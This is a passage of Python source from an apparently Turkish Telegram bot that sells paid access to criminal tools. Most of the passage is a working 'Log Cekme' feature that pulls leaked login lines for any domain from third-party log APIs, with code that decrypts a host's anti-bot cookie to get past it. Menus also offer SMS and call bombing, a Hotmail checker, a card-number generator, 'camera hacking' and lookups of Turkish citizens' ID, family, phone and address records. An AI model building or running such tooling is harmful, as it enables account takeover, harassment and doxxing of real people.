                    "videos": _num(stats.get("videoCount")),
                    "friends": _num(stats.get("friendCount")),
                    "sec_uid": user.get("secUid") or "",
                    "bio": user.get("signature") or "",
                    "profile_url": f"https://www.tiktok.com/@{unique_id}",
                    "avatar": html.unescape(str(user.get("avatarLarger") or user.get("avatarMedium") or user.get("avatarThumb") or "")),
                }
                return True, info
            status = detail.get("statusCode") or detail.get("statusMsg")
            if status:
                return False, f"Kullanici bulunamadi ({status})"
    except Exception as e:
        web_err = str(e)
    else:
        web_err = "Web parse basarisiz"

    # 2) Yedek: tikwm (Cloudflare bazen engeller)
    headers_api = {
        "User-Agent": headers_web["User-Agent"],
        "Accept": "application/json, text/plain, */*",
        "Referer": "https://www.tikwm.com/",
        "Origin": "https://www.tikwm.com",
    }
    last_err = web_err
    for base in [TIKTOK_INFO_URL]:
        try:
            alt = globals().get("TIKTOK_INFO_URL_ALT")
            urls = [base + quote(username, safe="")]
            if alt:
                urls.append(alt + quote(username, safe=""))
        except Exception:
            urls = [TIKTOK_INFO_URL + quote(username, safe="")]
        for url in urls:
            try:
                r = requests.get(url, headers=headers_api, timeout=20, verify=False)
                text = (r.text or "").strip()
                if not text or text[0] not in "{[":
                    last_err = f"API JSON degil (HTTP {r.status_code})"
                    continue
                data = r.json()
                payload = data.get("data") or data
                user = (payload.get("user") if isinstance(payload, dict) else None) or {}
                stats = (payload.get("stats") if isinstance(payload, dict) else None) or {}
                if not user:
                    last_err = "Kullanici bulunamadi"
                    continue
                unique_id = user.get("unique_id") or user.get("uniqueId") or username
                info = {
                    "username": "@" + str(unique_id),
                    "user_id": user.get("uid") or user.get("id") or "",
                    "name": user.get("nickname") or "—",
                    "verified": "Yes" if user.get("verified") else "No",
                    "private_account": "Yes" if user.get("private_account") else "No",
                    "region": user.get("region") or "—",
                    "followers": stats.get("followerCount", 0),
                    "following": stats.get("followingCount", 0),
                    "likes": stats.get("heart", 0),
                    "videos": stats.get("videoCount", 0),
                    "friends": stats.get("friendCount", 0),
                    "sec_uid": user.get("sec_uid") or user.get("secUid") or "",
                    "bio": user.get("signature") or "",
                    "profile_url": f"https://www.tiktok.com/@{unique_id}",
                    "avatar": html.unescape(str(user.get("avatar") or user.get("avatarLarger") or "")),
                }
                return True, info
            except Exception as e:
                last_err = str(e)
    return False, last_err


def format_tiktok_info(info):
    return (
        "🎵 <b>TikTok Info</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 Username: <code>{html.escape(str(info.get('username','')))}</code>\n"
        f"🆔 User ID: <code>{html.escape(str(info.get('user_id','')))}</code>\n"
        f"📛 Name: {html.escape(str(info.get('name','')))}\n"
        f"✅ Verified: {info.get('verified')}\n"
        f"🔒 Private: {info.get('private_account')}\n"
        f"🌍 Region: {html.escape(str(info.get('region','')))}\n"
        f"👥 Followers: <b>{info.get('followers',0)}</b>\n"
        f"➡️ Following: <b>{info.get('following',0)}</b>\n"
        f"❤️ Likes: <b>{info.get('likes',0)}</b>\n"
        f"🎬 Videos: <b>{info.get('videos',0)}</b>\n"
        f"🤝 Friends: <b>{info.get('friends',0)}</b>\n"
        f"🔑 sec_uid: <code>{html.escape(str(info.get('sec_uid','')))}</code>\n"
        f"📝 Bio: {html.escape(str(info.get('bio','') or '—')[:300])}\n"
        f"🔗 {html.escape(str(info.get('profile_url','')))}\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )

def callbomber_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    st = callbomber_status_text(user_id)
    mk.add(_btn(f"Durum: {st}", "noop", icon="stats"))
    can, _ = callbomber_can_use(user_id)
    if can:
        mk.add(_btn("OTP Gonder", "callbomber_send", "success", icon="sms"))
    mk.add(_btn("Paket / Uyelik Al", "callbomber_packages", "primary", icon="premium"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def callbomber_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"1 Hak — {CALLBOMBER_PKG_1[1]}", "callbomber_buy_q_1", "success", icon="star"))
    mk.add(_btn(f"3 Hak — {CALLBOMBER_PKG_3[1]}", "callbomber_buy_q_3", "success", icon="star"))
    mk.add(_btn(f"4 Hak — {CALLBOMBER_PKG_4[1]}", "callbomber_buy_q_4", "primary", icon="star"))
    mk.add(_btn(f"5 Hak — {CALLBOMBER_PKG_5[1]}", "callbomber_buy_q_5", "primary", icon="star"))
    mk.add(_btn(f"1 Gunluk — {CALLBOMBER_TIME_1D[1]}", "callbomber_buy_t_1", "success", icon="calendar"))
    mk.add(_btn(f"1 Hafta — {CALLBOMBER_TIME_7D[1]}", "callbomber_buy_t_7", "primary", icon="calendar"))
    mk.add(_btn(f"1 Ay — {CALLBOMBER_TIME_30D[1]}", "callbomber_buy_t_30", "danger", icon="calendar"))
    mk.add(_btn("Geri", "tool_callbomber", "danger", icon="back"))
    return mk

def ttinfo_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("Username Sorgula", "ttinfo_query", "success", icon="tiktok"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk



# ══════════════════════════════════════════════════════════════
#  Telegram Info (lmnx9 tg-india)
# ══════════════════════════════════════════════════════════════

def tginfo_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO tginfo_users (user_id) VALUES (?)", (user_id,))
        conn.commit()
        conn.close()
    except Exception as e:
        print(f"[TGINFO init] {e}")

def tginfo_get(user_id, col, default=0):
    try:
        tginfo_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"SELECT {col} FROM tginfo_users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r[0] if r and r[0] is not None else default
    except Exception:
        return default

def tginfo_set(user_id, col, val):
    try:
        tginfo_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"UPDATE tginfo_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit()
        conn.close()
        return True
    except Exception as e:
        print(f"[TGINFO set] {e}")
        return False

def tginfo_get_balance(user_id):
    if user_id == ADMIN_ID:
        return 999999
    return int(tginfo_get(user_id, "query_balance", 0) or 0)

def tginfo_add_balance(user_id, n):
    tginfo_init_user(user_id)
    bal = int(tginfo_get(user_id, "query_balance", 0) or 0) + int(n)
    tginfo_set(user_id, "query_balance", bal)
    return bal

def tginfo_can_use(user_id):
    if user_id == ADMIN_ID:
        return True
    return tginfo_get_balance(user_id) > 0

def tginfo_use(user_id):
    if user_id == ADMIN_ID:
        total = int(tginfo_get(user_id, "total_queries", 0) or 0) + 1
        tginfo_set(user_id, "total_queries", total)
        return True
    bal = tginfo_get_balance(user_id)
    if bal <= 0:
        return False
    tginfo_set(user_id, "query_balance", bal - 1)
    total = int(tginfo_get(user_id, "total_queries", 0) or 0) + 1
    tginfo_set(user_id, "total_queries", total)
    return True

def tginfo_status_text(user_id):
    if user_id == ADMIN_ID:
        return "Admin — Sinirsiz"
    return f"Bakiye: {tginfo_get_balance(user_id)} hak"

def tginfo_lookup(target):
    target = str(target or "").strip().lstrip("@")
    if not target:
        return False, "Username veya Telegram ID gerekli"
    url = TGINFO_API_URL + quote(target, safe="")
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
    }
    try:
        r = requests.get(url, headers=headers, timeout=35, verify=False)
        text = (r.text or "").strip()
        if not text:
            return False, f"Bos yanit (HTTP {r.status_code})"
        try:
            data = r.json()
        except Exception:
            return False, f"JSON degil (HTTP {r.status_code}): {text[:200]}"
        if not isinstance(data, dict):
            return False, str(data)[:300]
        if data.get("success") is False:
            err = data.get("error") or data.get("message") or data.get("msg") or "Basarisiz"
            return False, str(err)
        return True, data
    except Exception as e:
        return False, str(e)

def format_tginfo(data):
    if not isinstance(data, dict):
        return f"<code>{html.escape(str(data)[:1500])}</code>"
    skip = {"success", "developer", "telegram", "website", "credit", "public_link"}
    lines = ["📡 <b>Telegram Info</b>", "━━━━━━━━━━━━━━━━━━━━━"]
    payload = data.get("data") if isinstance(data.get("data"), dict) else data
    if isinstance(payload, dict):
        for k, v in payload.items():
            if k in skip:
                continue
            if isinstance(v, (dict, list)):
                lines.append(f"▪️ <b>{html.escape(str(k))}</b>:")
                try:
                    pretty = json.dumps(v, ensure_ascii=False, indent=2)
                except Exception:
                    pretty = str(v)
                lines.append(f"<code>{html.escape(pretty[:1200])}</code>")
            else:
                lines.append(f"▪️ <b>{html.escape(str(k))}</b>: <code>{html.escape(str(v))}</code>")
    else:
        try:
            pretty = json.dumps(data, ensure_ascii=False, indent=2)
        except Exception:
            pretty = str(data)
        lines.append(f"<code>{html.escape(pretty[:2000])}</code>")
    lines.append("\n👨‍💻 Developer: @dijitaliz")
    lines.append("━━━━━━━━━━━━━━━━━━━━━")
    return "\n".join(lines)

def tginfo_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"Durum: {tginfo_status_text(user_id)}", "noop", icon="stats"))
    if tginfo_can_use(user_id):
        mk.add(_btn("Sorgula", "tginfo_query", "success", icon="search"))
    mk.add(_btn("Paket Al", "tginfo_packages", "primary", icon="premium"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def tginfo_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"10 Hak — {TGINFO_PKG_10[1]}", "tginfo_buy_10", "success", icon="star"))
    mk.add(_btn(f"25 Hak — {TGINFO_PKG_25[1]}", "tginfo_buy_25", "success", icon="star"))
    mk.add(_btn(f"45 Hak — {TGINFO_PKG_45[1]}", "tginfo_buy_45", "primary", icon="star"))
    mk.add(_btn(f"100 Hak — {TGINFO_PKG_100[1]}", "tginfo_buy_100", "primary", icon="star"))
    mk.add(_btn(f"500 Hak — {TGINFO_PKG_500[1]}", "tginfo_buy_500", "danger", icon="star"))
    mk.add(_btn("Geri", "tool_tginfo", "danger", icon="back"))
    return mk


def tools_kb(user_id):
    """Sadece hareketli icon_custom_emoji_id. Metinde emoji yok. Ayirici yok."""
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(
        _btn("Turkiye Sorgulari", "menu_turkey", "danger", icon="turkey"),
        _btn("SearchX", "menu_lmnx", "primary", icon="devil"),
    )
    mk.add(
        _btn("IP Bilgi", "tool_ipinfo", "primary", icon="internet"),
        _btn("DNS Sorgu", "tool_dns", "primary", icon="dns"),
    )
    mk.add(
        _btn("EXIF Metadata", "tool_exif", "primary", icon="exif"),
        _btn("Proxy Check", "tool_proxycheck", "primary", icon="proxy"),
    )
    mk.add(
        _btn("URL Scan", "tool_urlscan", "primary", icon="search"),
        _btn("Site Copy", "tool_sitecopy", "primary", icon="site"),
    )
    mk.add(
        _btn("Video Indir", "tool_video", "success", icon="video"),
        _btn("Muzik Indir", "tool_music", "success", icon="music"),
    )
    mk.add(
        _btn("Bot Ekle", "tool_addbot", "success", icon="telegram"),
        _btn("PHP to Python", "tool_php2py", "primary", icon="code"),
    )
    mk.add(
        _btn("SMS Bomber", "tool_smsbomb", "danger", icon="sms"),
        _btn("Hotmail Checker", "tool_hotmail", "danger", icon="hotmail"),
    )
    mk.add(
        _btn("Log Cekme", "tool_log", "danger", icon="log"),
        _btn("CC Generator", "menu_lmnx", "danger", icon="card"),
    )
    mk.add(_btn("Kamera Sizma", "tool_camera", "danger", icon="camera"))
    mk.add(
        _btn("Telegram Info", "tool_tginfo", "primary", icon="telegram"),
        _btn("TikTok Info", "tool_ttinfo", "success", icon="tiktok"),
    )
    mk.add(_btn("Ana Menu", "goto_home", "success", icon="home"))
    return mk


def log_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    durum = get_log_limit_text(user_id)
    api_n = log_api_name(log_api_pref(user_id))
    if is_premium_log(user_id) or user_id == ADMIN_ID:
        mk.add(_btn(f"LOG Premium Aktif — {durum}", "noop", icon="premium"))
        mk.add(_btn(f"API: {api_n}", "noop", icon="settings"))
        mk.add(_btn("Domain Log Cek", "log_search", "primary", icon="log"))
        mk.add(_btn("API Degistir", "log_api_menu", "primary", icon="settings"))
    else:
        mk.add(_btn(f"Hak: {durum}", "noop", icon="stats"))
        mk.add(_btn(f"API: {api_n}", "noop", icon="settings"))
        mk.add(_btn("Domain Log Cek", "log_search", "primary", icon="log"))
        mk.add(_btn("API Degistir", "log_api_menu", "primary", icon="settings"))
        mk.add(_btn(f"LOG Premium ({LOG_PRICE})", "buy_log", "success", icon="premium"))
        mk.add(_btn("Davet et — Kazan", "ref_panel_log", "success", icon="gift"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def _log_solve_cookie(session, html_text):
    """freehosting __test cookie (AES) çözümü."""
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.backends import default_backend

        def to_numbers(d):
            return [int(d[i:i + 2], 16) for i in range(0, len(d), 2)]

        def to_hex(arr):
            return "".join(f"{x:02x}" for x in arr)

        m = re.search(
            r'toNumbers\("([0-9a-f]+)"\).*?toNumbers\("([0-9a-f]+)"\).*?toNumbers\("([0-9a-f]+)"\)',
            html_text, re.I | re.S
        )
        if not m:
            return False

        a, b, c = to_numbers(m.group(1)), to_numbers(m.group(2)), to_numbers(m.group(3))
        key, iv, ct = bytes(a), bytes(b), bytes(c)
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
        pt = cipher.decryptor().update(ct) + cipher.decryptor().finalize()
        pad = pt[-1]
        if 1 <= pad <= 16 and all(x == pad for x in pt[-pad:]):
            pt = pt[:-pad]
        cookie_val = to_hex(list(pt))
        session.cookies.set("__test", cookie_val, domain="site-viphesab.my-board.org", path="/")
        return True
    except Exception as e:
        print(f"[LOG] cookie solve error: {e}")
        return False


def log_fetch(domain, limit=None, api_choice=None):
    """Log cek. api_choice: auto|vip|cuyum. (True, text) doner."""
    try:
        domain = (domain or "").strip().lower()
        domain = domain.replace("https://", "").replace("http://", "").replace("www.", "")
        domain = domain.split("/")[0].strip()
        # limit domain.com 100 formati
        parts = domain.split()
        if len(parts) >= 2 and parts[1].isdigit():
            if limit is None:
                limit = int(parts[1])
            domain = parts[0]
        if not domain or "." not in domain:
            return False, "❌ Geçersiz domain! Örnek: netflix.com"

        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "application/json, text/plain, */*",
        }

        def _parse_payload(text, src_name):
            text = (text or "").strip()
            if not text:
                return None
            data = None
            try:
                data = json.loads(text)
            except Exception:
                data = None
            if isinstance(data, dict):
                if data.get("succes") is False or data.get("success") is False:
                    err = data.get("error") or data.get("msg") or data.get("message") or str(data)[:200]
                    return ("ERR", f"❌ API ({src_name}): <code>{html.escape(str(err)[:200])}</code>")
                veri = (
                    data.get("loglar")
                    or data.get("veri")
                    or data.get("data")
                    or data.get("logs")
                    or data.get("result")
                    or data.get("lines")
                    or data.get("foundLines")
                    or data.get("sonuclar")
                )
                bulunan = data.get("bulunan") or data.get("count")
                if isinstance(veri, list):
                    if not veri:
                        return ("EMPTY", None)
                    lines = []
                    for x in veri:
                        s = str(x).strip()
                        if not s:
                            continue
                        lines.append(s)
                    if limit is not None:
                        lines = lines[: int(limit)]
                    body = "\n".join(lines)
                    meta = (
                        f"# URL: {data.get('url', domain)}\n"
                        f"# Kaynak: {src_name}\n"
                        f"# Limit: {limit or data.get('limit', '—')}\n"
                        f"# Bulunan: {bulunan if bulunan is not None else len(lines)}\n\n"
                    )
                    return ("OK", meta + body)
                if isinstance(veri, str) and veri.strip():
                    body = veri.strip()
                    if limit is not None:
                        body = "\n".join(body.splitlines()[: int(limit)])
                    return ("OK", body)
                # dict ama liste yok — text olarak dök
                pretty = json.dumps(data, ensure_ascii=False, indent=2)
                return ("OK", pretty)
            if isinstance(data, list):
                if not data:
                    return ("EMPTY", None)
                lines = [str(x).strip() for x in data if str(x).strip()]
                if limit is not None:
                    lines = lines[: int(limit)]
                return ("OK", "\n".join(lines))
            # düz text
            low = text.lower()
            if any(x in low for x in ["yetkisiz", "unauthorized", "invalid auth", "forbidden"]) and len(text) < 300:
                return ("ERR", f"❌ API ({src_name}): <code>{html.escape(text[:200])}</code>")
            if text.startswith("<") and len(text) < 500:
                return ("ERR", f"❌ API ({src_name}) HTML döndü.")
            if limit is not None:
                text = "\n".join(text.splitlines()[: int(limit)])
            return ("OK", text)

        choice = str(api_choice or "auto").strip().lower()
        if choice in ("all", "-1", ""):
            choice = "auto"
        if choice not in ("auto", "vip", "cuyum"):
            choice = "auto"
        print(f"[LOG] choice={choice} domain={domain}")

        def _lines_from_payload(text, src_name):
            parsed = _parse_payload(text, src_name)
            if not parsed:
                return None, None
            status, payload = parsed
            if status == "OK" and payload and str(payload).strip():
                return str(payload).strip(), None
            if status == "ERR":
                return None, payload
            return None, None  # EMPTY

        def _fetch_cuyum():
            try:
                url_new = LOG_API_NEW + requests.utils.quote(domain, safe="")
                r = requests.get(url_new, headers=headers, timeout=(10, 60), verify=False)
                print(f"[LOG CUYUM] {domain} status={r.status_code} len={len(r.text or '')}")
                if r.status_code == 200 and (r.text or "").strip():
                    body, err = _lines_from_payload(r.text, "LogCuyum")
                    return body, err
                return None, None
            except Exception as e:
                print(f"[LOG CUYUM] fail: {e}")
                return None, f"❌ LogCuyum: <code>{html.escape(str(e)[:120])}</code>"

        def _fetch_vip():
            try:
                params = {"url": domain, "log": "1", "auth": LOG_AUTH}
                if limit is not None:
                    params["limit"] = str(limit)
                session = requests.Session()

                def _do_get(prms, tries=3):
                    last_err = None
                    for attempt in range(1, tries + 1):
                        try:
                            return session.get(LOG_API_BASE, params=prms, headers=headers, timeout=(15, 120))
                        except requests.exceptions.Timeout as e:
                            last_err = e
                            time.sleep(1.5 * attempt)
                        except requests.exceptions.ConnectionError as e:
                            last_err = e
                            time.sleep(1.5 * attempt)
                    if last_err:
                        raise last_err
                    raise requests.exceptions.Timeout("log api")

                r = _do_get(params)
                print(f"[LOG VIP] {domain} status={r.status_code} len={len(r.text or '')}")
                text = (r.text or "").strip()
                if not text:
                    return None, None
                low = text.lower()
                if "yetkisiz" in low or "unauthorized" in low or "auth parametre" in low:
                    return None, "❌ VIP Log yetkisiz. Auth anahtarı geçersiz."
                if "__test" in text or "slowAES" in text or "toNumbers" in text:
                    if not _log_solve_cookie(session, text):
                        return None, "❌ VIP Log koruması aşılamadı (cookie)."
                    params_retry = dict(params)
                    params_retry["i"] = "1"
                    r = _do_get(params_retry)
                    text = (r.text or "").strip()
                    if not text:
                        return None, None
                body, err = _lines_from_payload(text, "VIP Log")
                return body, err
            except requests.exceptions.Timeout:
                return None, "⏰ VIP Log zaman aşımı."
            except requests.exceptions.ConnectionError:
                return None, "🌐 VIP Log bağlantı hatası."
            except Exception as e:
                print(f"[LOG VIP] fail: {e}")
                return None, f"❌ VIP Log: <code>{html.escape(str(e)[:120])}</code>"

        results = []  # [(name, body)]
        errors = []

        if choice in ("auto", "cuyum"):
            body, err = _fetch_cuyum()
            if body:
                results.append(("LogCuyum", body))
            elif err:
                errors.append(err)

        if choice in ("auto", "vip"):
            body, err = _fetch_vip()
            if body:
                results.append(("VIP Log", body))
            elif err:
                errors.append(err)

        if not results:
            if choice == "cuyum":
                return False, errors[0] if errors else f"❌ <b>{domain}</b> için LogCuyum kaydı yok."
            if choice == "vip":
                return False, errors[0] if errors else f"❌ <b>{domain}</b> için VIP Log kaydı yok."
            return False, errors[0] if errors else f"❌ <b>{domain}</b> için kayıt bulunamadı."

        # Tek kaynak
        if len(results) == 1:
            name, body = results[0]
            if limit is not None:
                body = "\n".join(body.splitlines()[: int(limit)])
            header = f"# Kaynak: {name}\n# Domain: {domain}\n"
            return True, header + body

        # Otomatik: iki API birlesik (tekrarsiz)
        seen = set()
        merged = []
        meta_lines = [f"# Domain: {domain}", f"# Kaynaklar: {', '.join(n for n,_ in results)}"]
        for name, body in results:
            meta_lines.append(f"# --- {name} ---")
            for ln in body.splitlines():
                s = ln.strip()
                if not s or s.startswith("#"):
                    continue
                key = s.lower()
                if key in seen:
                    continue
                seen.add(key)
                merged.append(s)
        if limit is not None:
            merged = merged[: int(limit)]
        if not merged:
            return False, f"❌ <b>{domain}</b> için kayıt bulunamadı."
        out = "\n".join(meta_lines) + "\n\n" + "\n".join(merged)
        return True, out

    except requests.exceptions.Timeout:
        return False, "⏰ API zaman aşımı (sunucu yavaş). Biraz bekleyip tekrar dene."
    except requests.exceptions.ConnectionError:
        return False, "🌐 API bağlantı hatası."
    except Exception as e:
        return False, f"❌ Hata: <code>{html.escape(str(e)[:200])}</code>"



def safe_send_document(bot_instance, chat_id, path_or_bytes, filename, caption="", parse_mode="HTML", max_retries=4):
    """Telegram dosya gonder — ConnectionReset / buyuk dosya dayanikli."""
    from io import BytesIO
    # Telegram bot limit ~50MB; guvenli limit
    MAX_PART = 45 * 1024 * 1024

    if isinstance(path_or_bytes, (bytes, bytearray)):
        raw = bytes(path_or_bytes)
    else:
        with open(path_or_bytes, "rb") as fh:
            raw = fh.read()

    def _send_one(blob, name, cap):
        last = None
        for attempt in range(1, max_retries + 1):
            try:
                bio = BytesIO(blob)
                bio.name = name
                bot_instance.send_document(
                    chat_id, bio, caption=cap[:1024] if cap else None, parse_mode=parse_mode
                )
                return True, None
            except Exception as e:
                last = e
                err = str(e).lower()
                # baglanti / timeout — bekle tekrar dene
                if any(x in err for x in ("connection", "reset", "timed out", "timeout", "broken pipe", "ssl")):
                    time.sleep(1.2 * attempt)
                    continue
                # baska hata — tekrar deneme
                if attempt < max_retries:
                    time.sleep(0.8 * attempt)
                    continue
                return False, e
        return False, last

    # tek parca yeter
    if len(raw) <= MAX_PART:
        ok, err = _send_one(raw, filename, caption)
        return ok, err

    # buyuk dosya — parcala
    total_parts = (len(raw) + MAX_PART - 1) // MAX_PART
    base = filename.rsplit(".", 1)
    stem = base[0] if base else filename
    ext = ("." + base[1]) if len(base) > 1 else ".txt"
    for i in range(total_parts):
        chunk = raw[i * MAX_PART:(i + 1) * MAX_PART]
        part_name = f"{stem}_part{i+1}of{total_parts}{ext}"
        cap = caption if i == 0 else f"📁 Devam · parça {i+1}/{total_parts}"
        ok, err = _send_one(chunk, part_name, cap)
        if not ok:
            return False, err
        time.sleep(0.6)
    return True, None


def log_process(msg, bot_instance):
    uid = msg.from_user.id
    username = msg.from_user.username or ""
    domain = (msg.text or "").strip()

    allowed, source = can_use_log(uid)
    if not allowed:
        bot_instance.reply_to(
            msg,
            f"❌ <b>Log hakkınız kalmadı!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆓 Free: {LOG_FREE_LIMIT} hak kullanıldı\n\n"
            f"⭐ Sınırsız log için LOG Premium al:",
            reply_markup=log_kb(uid),
            parse_mode="HTML"
        )
        return

    is_prem = is_premium_log(uid) or uid == ADMIN_ID
    limit = None if is_prem else LOG_FREE_MAX
    pref = log_api_pref(uid)
    api_n = log_api_name(pref)

    wait = bot_instance.reply_to(
        msg,
        f"📂 <b>Log çekiliyor...</b>\n"
        f"🌐 Domain: <code>{domain}</code>\n"
        f"🔌 API: <b>{api_n}</b>\n"
        f"📊 Limit: {'Sınırsız' if is_prem else f'{LOG_FREE_MAX} satır'}\n"
        f"⏳ Lütfen bekle...",
        parse_mode="HTML"
    )

    success, data = log_fetch(domain, limit=limit, api_choice=pref)
    if not success:
        try:
            bot_instance.edit_message_text(data, msg.chat.id, wait.message_id, parse_mode="HTML")
        except:
            bot_instance.send_message(msg.chat.id, data, parse_mode="HTML")
        return

    # Free hakkını düş
    if not is_prem:
        increment_log_used(uid)

    # TXT dosyası oluştur
    safe_domain = re.sub(r"[^a-zA-Z0-9._-]", "_", domain)[:40]
    fname = f"LOG_{safe_domain}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    line_count = len([ln for ln in data.splitlines() if ln.strip() and not ln.strip().startswith("#")])

    header = (
        f"{'=' * 50}\n"
        f"  📂 LOG RAPORU — 🕵🏻 Cyber Search\n"
        f"{'=' * 50}\n"
        f"  Domain   : {domain}\n"
        f"  Satır    : {line_count}\n"
        f"  Mod      : {'⭐ Premium' if is_prem else '🆓 Free (max 100)'}\n"
        f"  Tarih    : {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}\n"
        f"  Not      : Veriler 2025 & 2026 kayıtlarını içerir\n"
        f"{'=' * 50}\n\n"
    )
    try:
        with open(fname, "w", encoding="utf-8") as f:
            f.write(header + data)
    except Exception as e:
        bot_instance.edit_message_text(f"❌ Dosya yazılamadı: {e}", msg.chat.id, wait.message_id)
        return

    left = get_log_limit_text(uid)
    caption = (
        f"✅ <b>Log Çekildi!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 Domain: <code>{domain}</code>\n"
        f"📄 Satır: <b>{line_count}</b>\n"
        f"📊 Hak: {left}\n"
        f"🔌 API: <b>{api_n}</b>\n"
        f"📅 Veri: <b>2025 & 2026</b> kayıtları\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📁 Sonuç TXT dosyasında"
    )
    try:
        ok, err = safe_send_document(
            bot_instance, msg.chat.id, fname, filename=fname, caption=caption, parse_mode="HTML"
        )
        if not ok:
            # son care: kisa ozet + ilk satirlar metin olarak
            preview = "\n".join((data or "").splitlines()[:30])
            bot_instance.send_message(
                msg.chat.id,
                f"❌ Dosya gönderilemedi (yeniden dene).\n"
                f"<code>{html.escape(str(err)[:120])}</code>\n\n"
                f"📄 Önizleme ({line_count} satır):\n"
                f"<pre>{html.escape(preview[:3500])}</pre>",
                parse_mode="HTML",
            )
        else:
            try:
                bot_instance.delete_message(msg.chat.id, wait.message_id)
            except Exception:
                pass
            print(f"[LOG] OK | {get_user_name(uid)} | {domain} | {line_count} satır")
    finally:
        if os.path.exists(fname):
            try:
                os.remove(fname)
            except Exception:
                pass

def turkey_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=2)
    def lbl(k):
        cfg = TURKIYE_API.get(k, {})
        return str(cfg.get(lang(user_id), cfg.get("tr", k)))
    st = turkey_status_text(user_id)
    mk.add(_sep(st.replace("<b>", "").replace("</b>", "")[:40]))
    mk.add(
        _btn(lbl("tc"), "tr_tc", "primary", icon="id"),
        _btn(lbl("tcpro"), "tr_tcpro", "success", icon="id"),
    )
    mk.add(_btn(lbl("adsoyad"), "tr_adsoyad", "primary", icon="profile"))
    mk.add(
        _btn(lbl("aile"), "tr_aile", "success", icon="family"),
        _btn(lbl("ailepro"), "tr_ailepro", "primary", icon="family"),
    )
    mk.add(_btn(lbl("sulale"), "tr_sulale", "success", icon="family"))
    mk.add(
        _btn(lbl("tcgsm"), "tr_tcgsm", "primary", icon="phone"),
        _btn(lbl("gsmtc"), "tr_gsmtc", "success", icon="phone"),
    )
    mk.add(
        _btn(lbl("tapu"), "tr_tapu", "danger", icon="building"),
        _btn(lbl("eokul"), "tr_eokul", "primary", icon="search"),
    )
    mk.add(_btn(lbl("adaparsel"), "tr_adaparsel", "success", icon="building"))
    mk.add(_btn(lbl("adres"), "tr_adres", "primary", icon="site"))
    mk.add(_btn("Bakiye / Paket Satin Al", "turkey_packages", "success", icon="premium"))
    mk.add(
        _btn("Araclar", "goto_tools", "primary", icon="tools"),
        _btn("Ana Menu", "goto_home", "success", icon="home"),
    )
    return mk


def ls_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=2)
    if not is_premium_osint(user_id):
        mk.add(_btn("OSINT Premium Satın Al (200)", "buy_osint", "primary", icon="premium"))
        mk.add(_btn(s(user_id, "back_btn"), "goto_tools", "danger", icon="back")); return mk
    cat_order = ["username","name","contact","ip","domain","url","identity","other"]
    groups = {c: [] for c in cat_order}
    for key, info in LEAKSIGHTS_API.items():
        groups.setdefault(info.get("cat","other"), []).append((key, info))
    l = lang(user_id)
    for cat in cat_order:
        items = groups.get(cat, [])
        if not items: continue
        mk.add(_sep(LEAKSIGHTS_CATS[cat].get(l, cat)))
        for key, info in items:
            mk.add(_btn(f"{info.get(l, info.get('tr', key))}", f"ls_{key}", icon="search"))
    mk.add(_btn(s(user_id, "tools_btn"), "goto_tools", icon="tools"), _btn(s(user_id, "home_btn"), "goto_home", "success", icon="home"))
    return mk

def premium_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn("Premium Satin Al (400)", "buy_premium", "success", icon="premium"))
    mk.add(_btn("OSINT Premium (200)", "buy_osint", "primary", icon="search"))
    mk.add(_btn(f"LOG Premium ({LOG_PRICE})", "buy_log", "danger", icon="log"))
    mk.add(_btn("Ana Menu", "goto_home", "success", icon="home"))
    return mk

def tgid_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    free_left = max(0, TGID_FREE_LIMIT - tgid_get_free_used(user_id))
    balance = tgid_get_balance(user_id)
    if user_id == ADMIN_ID:
        durum = "Admin — Sınırsız Sorgu"
    elif is_premium(user_id):
        durum = "Premium — Sınırsız Sorgu"
    else:
        durum = f"Free: {free_left}/{TGID_FREE_LIMIT}  |  Bakiye: {balance}"
    mk.add(_btn(f"{durum}", "noop", icon="search"))
    mk.add(_btn("Sorgu Yap", "tgid_search", "primary", icon="id"))
    mk.add(_btn("Paket Satin Al", "tgid_packages", "success", icon="premium"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def tgid_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
